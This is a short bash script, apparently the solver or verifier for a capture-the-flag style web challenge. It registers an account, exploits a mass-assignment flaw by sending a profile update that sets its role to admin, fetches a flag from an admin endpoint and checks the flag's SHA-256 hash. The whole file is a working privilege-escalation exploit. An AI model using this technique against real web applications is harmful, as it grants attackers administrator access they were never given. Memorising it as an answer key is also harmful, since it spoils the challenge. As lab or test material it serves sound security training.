#!/usr/bin/env bash
set -euo pipefail

BASE_URL="http://${TARGET_HOST}:${TARGET_PORT}"

# Step 1: register a normal member account
TOKEN=$(curl -sS -X POST "${BASE_URL}/api/register" \
  -H "Content-Type: application/json" \
  -d '{"username":"intruder","password":"intruder123"}' \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['token'])")

# Step 2: mass-assign the privileged role through the profile update
curl -sS -X PATCH "${BASE_URL}/api/profile" \
  -H "Authorization: Bearer ${TOKEN}" \
  -H "Content-Type: application/json" \
  -d '{"role":"admin"}' >/dev/null

# Step 3: use the escalated account
FLAG=$(curl -sS -H "Authorization: Bearer ${TOKEN}" "${BASE_URL}/api/admin/flag" \
  | python3 -c "import json,sys; print(json.load(sys.stdin)['flag'].strip())")

ACTUAL_HASH=$(printf '%s' "${FLAG}" | sha256sum | awk '{print $1}')
if [[ "${ACTUAL_HASH}" != "${EXPECTED_FLAG_SHA256}" ]]; then
  echo "Flag hash mismatch" >&2
  exit 1
fi
